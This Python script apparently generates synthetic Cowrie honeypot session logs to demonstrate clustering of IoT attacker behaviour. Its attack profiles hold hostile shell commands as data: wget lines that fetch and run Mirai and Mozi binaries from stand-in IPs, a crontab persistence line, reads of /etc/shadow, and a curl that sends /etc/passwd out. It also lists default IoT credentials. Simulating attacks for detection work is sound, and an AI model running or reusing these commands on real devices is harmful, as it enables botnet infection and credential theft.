"""Generate realistic isolated Cowrie SSH/Telnet IoT honeypot JSON session logs.

100% safe, offline, and reproducible — models ~91% repetitive brute-force noise
and ~9% post-compromise Mirai/Mozi/Recon IoT intrusions across rotating IPs so
Attacker Behavioral DNA clustering can be demonstrated cleanly.
"""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

from src.config import DATA_DIR, SAMPLE_LOG_PATH

DEFAULT_CREDS = [
    ("root", "admin"),
    ("root", "123456"),
    ("root", "xc3511"),
    ("admin", "admin"),
    ("root", "vizxv"),
    ("ubnt", "ubnt"),
    ("pi", "raspberry"),
    ("support", "support"),
    ("user", "12345"),
    ("root", "juantech"),
]

# Repeating attacker command-sequence profiles (for Behavioral DNA across rotating IPs)
ATTACK_PROFILES: list[dict[str, Any]] = [
    {
        "dna_label": "Mirai-Dropper Cluster #1",
        "family": "Mirai-ARM7",
        "commands": [
            "enable",
            "system",
            "shell",
            "sh",
            "cd /tmp || cd /var/run; wget http://198.51.100.44/bins/mirai.arm7 -O .m; chmod +x .m; ./.m iot.cam",
            "rm -rf .m",
        ],
        "probe_path": "/etc/hikvision_cam.cfg",
        "sensor": "iot-cam-decoy-01",
    },
    {
        "dna_label": "Mirai-Dropper Cluster #1",
        "family": "Mirai-MIPS",
        "commands": [
            "enable",
            "shell",
            "sh",
            "cd /tmp; wget http://198.51.100.44/bins/mirai.mips -O .x; chmod 777 .x; ./.x router.mips",
            "rm -rf .x",
        ],
        "probe_path": "/etc/dlink_router.conf",
        "sensor": "iot-router-decoy-02",
    },
    {
        "dna_label": "Mozi-P2P Persistence Cluster #2",
        "family": "Mozi-Bot",
        "commands": [
            "uname -a; cat /proc/cpuinfo",
            "busybox wget http://203.0.113.77:8080/mozi.m -O /tmp/mozi; chmod +x /tmp/mozi",
            "echo '@reboot /tmp/mozi' >> /etc/crontab",
            "/tmp/mozi",
        ],
        "probe_path": "/etc/crontab",
        "sensor": "iot-router-decoy-02",
    },
    {
        "dna_label": "Credential-Harvester Recon Cluster #3",
        "family": "IoT-Recon-Scanner",
        "commands": [
            "uname -m",
            "cat /etc/passwd; cat /etc/shadow",
            "netstat -antp || ss -tulnp",
            "curl -s http://203.0.113.91/exfil -d @/etc/passwd",
        ],
        "probe_path": "/etc/shadow",
        "sensor": "iot-nvr-decoy-03",
    },
]


def _make_ip(rng: random.Random, subnet: str = "192.168.56") -> str:
    return f"{subnet}.{rng.randint(10, 245)}"


def generate_cowrie_dataset(
    total_sessions: int = 120,
    critical_sessions: int = 10,
    seed: int = 42,
    output_path: Path = SAMPLE_LOG_PATH,
) -> list[dict[str, Any]]:
    """Generate a list of Cowrie-format JSON events and save as NDJSON/JSON."""
    rng = random.Random(seed)
    base_time = datetime(2026, 12, 7, 8, 0, 0, tzinfo=timezone.utc)
    events: list[dict[str, Any]] = []

    critical_indices = set(rng.sample(range(total_sessions), k=min(critical_sessions, total_sessions)))

    for idx in range(total_sessions):
        session_id = f"hp-{idx + 1:04d}"
        ts = base_time + timedelta(seconds=idx * rng.randint(25, 95))
        is_critical = idx in critical_indices
        src_ip = _make_ip(rng, "192.168.56" if is_critical else "10.0.42")
        protocol = rng.choice(["ssh", "telnet"])
        dst_port = 2222 if protocol == "ssh" else 2223
        sensor = rng.choice(["iot-cam-decoy-01", "iot-router-decoy-02", "iot-nvr-decoy-03"])

        events.append(
            {
                "eventid": "cowrie.session.connect",
                "timestamp": ts.isoformat(),
                "session": session_id,
                "src_ip": src_ip,
                "dst_port": dst_port,
                "protocol": protocol,
                "sensor": sensor,
            }
        )

        if not is_critical:
            # Noisy automated brute-force scan (91%+ of traffic)
            attempts = rng.randint(1, 5)
            for a in range(attempts):
                user, pwd = rng.choice(DEFAULT_CREDS)
                ts_a = ts + timedelta(milliseconds=350 * (a + 1))
                events.append(
                    {
                        "eventid": "cowrie.login.failed",
                        "timestamp": ts_a.isoformat(),
                        "session": session_id,
                        "src_ip": src_ip,
                        "username": user,
                        "password": pwd,
                        "sensor": sensor,
                    }
                )
            events.append(
                {
                    "eventid": "cowrie.session.closed",
                    "timestamp": (ts + timedelta(seconds=round(rng.uniform(0.8, 3.2), 2))).isoformat(),
                    "session": session_id,
                    "src_ip": src_ip,
                    "duration": round(rng.uniform(0.8, 3.2), 2),
                    "sensor": sensor,
                }
            )
        else:
            profile = ATTACK_PROFILES[idx % len(ATTACK_PROFILES)]
            # 1-2 failed attempts then login success + post-compromise commands
            for a in range(rng.randint(1, 2)):
                user, pwd = rng.choice(DEFAULT_CREDS)
                events.append(
                    {
                        "eventid": "cowrie.login.failed",
                        "timestamp": (ts + timedelta(seconds=a + 1)).isoformat(),
                        "session": session_id,
                        "src_ip": src_ip,
                        "username": user,
                        "password": pwd,
                        "sensor": profile["sensor"],
                    }
                )

            login_user, login_pwd = rng.choice(DEFAULT_CREDS[:4])
            events.append(
                {
                    "eventid": "cowrie.login.success",
                    "timestamp": (ts + timedelta(seconds=3)).isoformat(),
                    "session": session_id,
                    "src_ip": src_ip,
                    "username": login_user,
                    "password": login_pwd,
                    "sensor": profile["sensor"],
                }
            )

            cmd_time = ts + timedelta(seconds=4)
            for c_idx, cmd in enumerate(profile["commands"]):
                cmd_time = cmd_time + timedelta(seconds=rng.randint(1, 3))
                events.append(
                    {
                        "eventid": "cowrie.command.input",
                        "timestamp": cmd_time.isoformat(),
                        "session": session_id,
                        "src_ip": src_ip,
                        "input": cmd,
                        "sensor": profile["sensor"],
                    }
                )
                if "wget " in cmd or "curl " in cmd:
                    events.append(
                        {
                            "eventid": "cowrie.session.file_download",
                            "timestamp": (cmd_time + timedelta(milliseconds=450)).isoformat(),
                            "session": session_id,
                            "src_ip": src_ip,
                            "url": "http://198.51.100.44/bins/mirai.arm7"
                            if "mirai" in cmd
                            else ("http://203.0.113.77:8080/mozi.m" if "mozi" in cmd else "http://203.0.113.91/exfil"),
                            "outfile": f"/tmp/payload_{idx}_{c_idx}",
                            "sensor": profile["sensor"],
                        }
                    )

            duration = round((cmd_time - ts).total_seconds() + 1.5, 2)
            events.append(
                {
                    "eventid": "cowrie.session.closed",
                    "timestamp": (cmd_time + timedelta(seconds=1.5)).isoformat(),
                    "session": session_id,
                    "src_ip": src_ip,
                    "duration": duration,
                    "sensor": profile["sensor"],
                }
            )

    DATA_DIR.mkdir(parents=True, exist_ok=True)
    output_path.write_text(json.dumps(events, indent=2), encoding="utf-8")
    return events


def make_live_replay_attack(src_ip: str = "192.168.56.99") -> list[dict[str, Any]]:
    """Return a fresh simulated Mirai-ARM7 attack session for the live demo button."""
    now = datetime.now(timezone.utc)
    sid = f"hp-live-{now.strftime('%H%M%S')}"
    return [
        {
            "eventid": "cowrie.session.connect",
            "timestamp": now.isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "dst_port": 2223,
            "protocol": "telnet",
            "sensor": "iot-cam-decoy-01",
        },
        {
            "eventid": "cowrie.login.failed",
            "timestamp": (now + timedelta(seconds=1)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "username": "root",
            "password": "xc3511",
            "sensor": "iot-cam-decoy-01",
        },
        {
            "eventid": "cowrie.login.success",
            "timestamp": (now + timedelta(seconds=2)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "username": "root",
            "password": "admin",
            "sensor": "iot-cam-decoy-01",
        },
        {
            "eventid": "cowrie.command.input",
            "timestamp": (now + timedelta(seconds=3)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "input": "enable; system; shell; sh",
            "sensor": "iot-cam-decoy-01",
        },
        {
            "eventid": "cowrie.command.input",
            "timestamp": (now + timedelta(seconds=5)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "input": "cd /tmp; wget http://198.51.100.44/bins/mirai.arm7 -O .m; chmod +x .m; ./.m iot.cam",
            "sensor": "iot-cam-decoy-01",
        },
        {
            "eventid": "cowrie.session.file_download",
            "timestamp": (now + timedelta(seconds=6)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "url": "http://198.51.100.44/bins/mirai.arm7",
            "outfile": "/tmp/.m",
            "sensor": "iot-cam-decoy-01",
        },
        {
            "eventid": "cowrie.session.closed",
            "timestamp": (now + timedelta(seconds=8)).isoformat(),
            "session": sid,
            "src_ip": src_ip,
            "duration": 8.0,
            "sensor": "iot-cam-decoy-01",
        },
    ]


if __name__ == "__main__":
    evts = generate_cowrie_dataset()
    print(f"Generated {len(evts)} Cowrie events across 120 sessions -> {SAMPLE_LOG_PATH}")
